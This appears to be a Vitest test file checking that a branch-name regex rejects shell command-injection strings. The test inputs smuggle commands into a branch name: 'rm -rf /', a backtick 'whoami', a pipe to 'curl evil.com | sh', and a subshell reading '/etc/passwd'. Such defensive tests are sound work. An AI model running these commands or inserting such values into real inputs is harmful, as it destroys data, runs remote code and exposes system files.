import { describe, it, expect } from "vitest";

const BRANCH_REGEX = /^[a-zA-Z0-9_./-]{1,100}$/;

describe("Command Injection (AC-08..11)", () => {
  it("AC-08 rejects ';' injection", () => {
    expect(BRANCH_REGEX.test("main; rm -rf /")).toBe(false);
  });
  it("AC-09 rejects backtick injection", () => {
    expect(BRANCH_REGEX.test("main`whoami`")).toBe(false);
  });
  it("AC-10 rejects pipe injection", () => {
    expect(BRANCH_REGEX.test("main | curl evil.com | sh")).toBe(false);
  });
  it("AC-11 rejects subshell injection", () => {
    expect(BRANCH_REGEX.test("main$(cat /etc/passwd)")).toBe(false);
  });
});
